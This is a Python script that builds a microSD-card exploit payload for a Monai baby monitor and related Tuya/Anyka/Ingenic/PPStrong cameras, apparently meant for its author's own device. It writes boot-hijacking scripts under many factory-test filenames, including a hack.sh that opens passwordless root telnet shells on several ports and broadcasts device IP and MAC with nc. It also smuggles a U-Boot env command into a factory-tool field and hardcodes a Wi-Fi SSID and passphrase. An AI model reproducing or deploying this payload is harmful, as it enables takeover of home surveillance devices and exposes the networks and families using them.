#!/usr/bin/env python3
"""
Monai Baby Monitor - Comprehensive MicroSD Payload Builder
Constructs every known Tuya / Anyka / Ingenic / PPStrong exploit and boot vector.
Guarantees strict Unix LF (\\n) line endings on all scripts and configs.
"""

import os
import shutil
import zipfile

PAYLOAD_DIR = r"C:\Tools\Dev\monai-service\sd_card_payload"
TARGET_DRIVE = r"F:"

# Ensure payload directory exists
os.makedirs(PAYLOAD_DIR, exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "bin"), exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "logs"), exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "tuya_test"), exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "tuya", "fac", "script"), exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "custom", "configs"), exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "custom", "scripts"), exist_ok=True)
os.makedirs(os.path.join(PAYLOAD_DIR, "custom", "bin"), exist_ok=True)

def write_unix_file(path, content):
    """Write text with strict Unix LF line endings."""
    clean_content = content.replace("\r\n", "\n").replace("\r", "\n")
    with open(path, "wb") as f:
        f.write(clean_content.encode("utf-8"))
    print(f"Wrote (UNIX LF): {path} ({os.path.getsize(path)} bytes)")

# 1. Master hack.sh
HACK_SH = """#!/bin/sh
# ==============================================================================
# Monai Baby Monitor - Autonomous Hardware Bridge & Telemetry Beacon
# Supports: Anyka AK3918 / Ingenic T10/T20/T30/T31 / Sigmastar / Goke / Xiongmai
# Author: MulattoTech / Dylan Mellor & Antigravity
# ==============================================================================

# Prevent duplicate concurrent executions
LOCK_FILE="/tmp/monai_hack.lock"
if [ -f "$LOCK_FILE" ]; then
    PID=$(cat "$LOCK_FILE" 2>/dev/null)
    if [ -n "$PID" ] && kill -0 "$PID" 2>/dev/null; then
        exit 0
    fi
fi
echo $$ > "$LOCK_FILE"

# Locate SD card mount directory
SD_PATH=""
for p in /mnt /tmp/sd /mnt/sdcard /mnt/mmc /mnt/mmc01 /sdcard /media/sdcard /mnt/media; do
    if [ -f "$p/hack.sh" ] || [ -f "$p/_ak39_factory.ini" ]; then
        SD_PATH="$p"
        break
    fi
done

if [ -z "$SD_PATH" ]; then
    SELF_DIR=$(cd "$(dirname "$0")" 2>/dev/null && pwd)
    if [ -n "$SELF_DIR" ] && [ "$SELF_DIR" != "/" ] && [ "$SELF_DIR" != "/tmp" ]; then
        SD_PATH="$SELF_DIR"
    fi
fi

if [ -z "$SD_PATH" ]; then
    mkdir -p /tmp/sd
    mount -t vfat /dev/mmcblk0p1 /tmp/sd 2>/dev/null || mount /dev/mmcblk0p1 /tmp/sd 2>/dev/null || mount /dev/mmcblk0 /tmp/sd 2>/dev/null
    if [ -f "/tmp/sd/hack.sh" ]; then
        SD_PATH="/tmp/sd"
    fi
fi

[ -z "$SD_PATH" ] && SD_PATH="/mnt"

LOGS_DIR="${SD_PATH}/logs"
mkdir -p "$LOGS_DIR" 2>/dev/null
BOOT_LOG="${LOGS_DIR}/bootstrap.log"
SYS_LOG="${LOGS_DIR}/system_telemetry.txt"

log() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null || date)] $*" >> "$BOOT_LOG"
}

log "=== MONAI BOOT HOOK ACTIVATED ==="
log "Mounted path: ${SD_PATH}"

# Write detailed system telemetry
{
    echo "========================================="
    echo "MONAI BABY MONITOR HARDWARE TELEMETRY"
    echo "Timestamp: $(date)"
    echo "========================================="
    echo "--- UNAME ---"
    uname -a 2>/dev/null
    echo "--- CPU INFO ---"
    cat /proc/cpuinfo 2>/dev/null
    echo "--- VERSION ---"
    cat /proc/version 2>/dev/null
    echo "--- CMDLINE ---"
    cat /proc/cmdline 2>/dev/null
    echo "--- MOUNTS ---"
    cat /proc/mounts 2>/dev/null
    echo "--- NETWORK INTERFACES ---"
    ifconfig -a 2>/dev/null || ip addr 2>/dev/null
    echo "--- LISTENING PORTS ---"
    netstat -tulpn 2>/dev/null || netstat -an 2>/dev/null
    echo "--- RUNNING PROCESSES ---"
    ps aux 2>/dev/null || ps 2>/dev/null
    echo "--- ROOT DIRECTORY ---"
    ls -la / 2>/dev/null
    echo "--- USR BIN / USR SBIN ---"
    ls -la /usr/bin 2>/dev/null
    ls -la /usr/sbin 2>/dev/null
    echo "--- TMP DIRECTORY ---"
    ls -la /tmp 2>/dev/null
    echo "========================================="
} > "$SYS_LOG" 2>&1

log "System telemetry written to ${SYS_LOG}"

# Set executable bits on bundled binaries
chmod +x "${SD_PATH}/bin/"* 2>/dev/null
chmod +x "${SD_PATH}/custom/bin/"* 2>/dev/null
chmod +x "${SD_PATH}/custom/scripts/"* 2>/dev/null

# Select working busybox binary
BB_BIN=""
if [ -x "${SD_PATH}/bin/busybox-armv5l" ] && "${SD_PATH}/bin/busybox-armv5l" true 2>/dev/null; then
    BB_BIN="${SD_PATH}/bin/busybox-armv5l"
    log "ARMv5L static Busybox verified"
elif [ -x "${SD_PATH}/bin/busybox-mipsel" ] && "${SD_PATH}/bin/busybox-mipsel" true 2>/dev/null; then
    BB_BIN="${SD_PATH}/bin/busybox-mipsel"
    log "MIPS static Busybox verified"
elif which busybox >/dev/null 2>&1; then
    BB_BIN="busybox"
    log "System Busybox detected"
fi

# 1. Start Telnet Server (Multi-port, no password)
start_telnet() {
    log "Starting Telnet daemon..."
    telnetd -p 23 -l /bin/sh 2>/dev/null || /usr/sbin/telnetd -p 23 -l /bin/sh 2>/dev/null || \\
    ( [ -n "$BB_BIN" ] && $BB_BIN telnetd -p 23 -l /bin/sh 2>/dev/null ) &
    
    telnetd -p 24 -l /bin/sh 2>/dev/null || ( [ -n "$BB_BIN" ] && $BB_BIN telnetd -p 24 -l /bin/sh 2>/dev/null ) &
    telnetd -p 2323 -l /bin/sh 2>/dev/null || ( [ -n "$BB_BIN" ] && $BB_BIN telnetd -p 2323 -l /bin/sh 2>/dev/null ) &
    log "Telnet services spawned on ports 23, 24, 2323"
}
start_telnet

# 2. Check for native RTSP services
check_rtsp() {
    log "Probing local network ports..."
    for port in 554 8554 80 8090 6668; do
        if netstat -an 2>/dev/null | grep -q ":$port "; then
            log "Port $port is LISTENING"
        fi
    done
}
check_rtsp

# 3. Continuous UDP Heartbeat Beacon Loop
beacon_loop() {
    log "Entering background UDP Heartbeat broadcast loop..."
    while true; do
        LOCAL_IP=$(ifconfig wlan0 2>/dev/null | grep 'inet ' | awk '{print $2}' | sed 's/addr://')
        [ -z "$LOCAL_IP" ] && LOCAL_IP=$(ifconfig 2>/dev/null | grep 'inet ' | grep -v '127.0.0.1' | awk '{print $2}' | sed 's/addr://' | head -n1)
        [ -z "$LOCAL_IP" ] && LOCAL_IP="192.168.1.209"

        MAC=$(cat /sys/class/net/wlan0/address 2>/dev/null || ifconfig 2>/dev/null | grep -i 'hwaddr' | awk '{print $NF}' | head -n1)
        TS=$(date +%s 2>/dev/null || echo "0")
        UPTIME=$(cat /proc/uptime 2>/dev/null | awk '{print $1}')
        
        MSG="MONAI_BEACON: IP=${LOCAL_IP}, MAC=${MAC}, DEV=ebf350448d6bc7a396g0e8, UP=${UPTIME}, TS=${TS}"

        if [ -n "$BB_BIN" ]; then
            echo "$MSG" | $BB_BIN nc -u -w1 -b 255.255.255.255 50555 2>/dev/null
            echo "$MSG" | $BB_BIN nc -u -w1 192.168.1.255 50555 2>/dev/null
        elif which nc >/dev/null 2>&1; then
            echo "$MSG" | nc -u -w1 -b 255.255.255.255 50555 2>/dev/null
            echo "$MSG" | nc -u -w1 192.168.1.255 50555 2>/dev/null
        fi

        sleep 5
    done
}

beacon_loop &

log "Master boot hook initialization complete. Stock Tuya processes continuing."
sync
"""
write_unix_file(os.path.join(PAYLOAD_DIR, "hack.sh"), HACK_SH)

# 2. hostapd launcher (hijacked by _ht_ap_mode.conf)
HOSTAPD_SH = """#!/bin/sh
# Firmware executes: /tmp/hostapd /etc/config/hostapd.conf -B
# Boot hook launcher

for p in /mnt /tmp/sd /mnt/sdcard /mnt/mmc /mnt/mmc01 /sdcard /media/sdcard; do
    if [ -f "$p/hack.sh" ]; then
        /bin/sh "$p/hack.sh" "$p" &
        break
    fi
done
"""
write_unix_file(os.path.join(PAYLOAD_DIR, "hostapd"), HOSTAPD_SH)

# 3. Generic script trampoline (used by all standard script names)
TRAMPOLINE_SH = """#!/bin/sh
# Monai IPC boot trampoline

for p in /mnt /tmp/sd /mnt/sdcard /mnt/mmc /mnt/mmc01 /sdcard /media/sdcard $(dirname "$0"); do
    if [ -f "$p/hack.sh" ]; then
        /bin/sh "$p/hack.sh" "$p" &
        break
    fi
done
"""

# Write all known script entrypoints
SCRIPT_NAMES = [
    "initrun.sh",
    "autorun.sh",
    "run.sh",
    "custom.sh",
    "factory.sh",
    "cpt_test.sh",
    "debug.sh",
    "factory_test.sh",
    "test.sh",
    "auto_test.sh",
    "ty_auto_test.sh",
    "auto_run.sh",
    "sd_init.sh",
    "ipc_debug.sh",
    "user_init.sh",
    "sdrun.sh"
]
for sname in SCRIPT_NAMES:
    write_unix_file(os.path.join(PAYLOAD_DIR, sname), TRAMPOLINE_SH)

# 4. tuya_test launcher
write_unix_file(os.path.join(PAYLOAD_DIR, "tuya_test", "tuya_test_ipc"), TRAMPOLINE_SH)

# 5. tuya/fac/script/ty_auto_test.sh
write_unix_file(os.path.join(PAYLOAD_DIR, "tuya", "fac", "script", "ty_auto_test.sh"), TRAMPOLINE_SH)

# 6. Flag and marker files
# _ht_ap_mode.conf (AP mode trigger)
write_unix_file(os.path.join(PAYLOAD_DIR, "_ht_ap_mode.conf"), "")

# tuya_test_wifi.txt (cmd_serverd trigger)
write_unix_file(os.path.join(PAYLOAD_DIR, "tuya_test_wifi.txt"), "")

# _ak39_factory.ini (Factory test mode trigger with current wifi credentials)
AK39_INI = """[wifi_station]
ssid=Coruscant
passphrase=putthepussyonthechainwax
ip=192.168.1.209
netmask=255.255.255.0
gateway=192.168.1.1

[aging_test]
aging_value=0
"""
write_unix_file(os.path.join(PAYLOAD_DIR, "_ak39_factory.ini"), AK39_INI)

# ppsFactoryTool.txt (PPStrong diagnostic trigger)
PPS_FACTORY = "module=wifi,,ssid=Coruscant,,password=putthepussyonthechainwax,,\n"
write_unix_file(os.path.join(PAYLOAD_DIR, "ppsFactoryTool.txt"), PPS_FACTORY)

# ppsMmcTool.txt (PPStrong boot trigger)
PPS_MMC = "style=upgrade,,writeAddr=0,,password=nothing,,writeLen=0,,fileName=env;env import 81808000;saveenv,,\n"
write_unix_file(os.path.join(PAYLOAD_DIR, "ppsMmcTool.txt"), PPS_MMC)

# 7. Create ZIP triggers (t31.zip, t30.zip, t20.zip, ak39.zip, tuya.zip, fac.zip)
ZIP_NAMES = ["t31.zip", "t30.zip", "t20.zip", "ak39.zip", "tuya.zip", "fac.zip"]
for zname in ZIP_NAMES:
    zpath = os.path.join(PAYLOAD_DIR, zname)
    with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("tuya/fac/script/ty_auto_test.sh", TRAMPOLINE_SH.replace("\r\n", "\n"))
    print(f"Created ZIP: {zpath} ({os.path.getsize(zpath)} bytes)")

# 8. Copy static binaries into sd_card_payload/bin
WORKSPACE = r"C:\Tools\Dev\monai-service"
for bname in ["busybox-armv5l", "busybox-mipsel", "mmc_busybox_real"]:
    src = os.path.join(WORKSPACE, bname)
    if os.path.exists(src):
        dst = os.path.join(PAYLOAD_DIR, "bin", "busybox" if bname == "mmc_busybox_real" else bname)
        shutil.copy2(src, dst)
        print(f"Copied binary: {dst} ({os.path.getsize(dst)} bytes)")

# Copy ptzctl into custom/bin/ptzctl
ptz_src = os.path.join(WORKSPACE, "ptzctl")
if os.path.exists(ptz_src):
    ptz_dst = os.path.join(PAYLOAD_DIR, "custom", "bin", "ptzctl")
    shutil.copy2(ptz_src, ptz_dst)
    print(f"Copied ptzctl: {ptz_dst} ({os.path.getsize(ptz_dst)} bytes)")

# 9. Additional custom configs and scripts
HACK_CONF = """# Main configuration file for SD customizations
TELNET=1
TELNET_PORT=24
DUMP_FORCE=0
OFFLINE=0
"""
write_unix_file(os.path.join(PAYLOAD_DIR, "custom", "configs", "hack.conf"), HACK_CONF)

TELNET_SH = """#!/bin/sh
SD_DIR="/tmp/sd"
for p in /mnt /tmp/sd /mnt/sdcard /mnt/mmc; do
    [ -d "$p" ] && SD_DIR="$p" && break
done
telnetd -p 24 -l /bin/sh 2>/dev/null &
"""
write_unix_file(os.path.join(PAYLOAD_DIR, "custom", "scripts", "telnet.sh"), TELNET_SH)

print("\n--- ALL PAYLOAD ASSETS CONSTRUCTED SUCCESSFULLY ---")
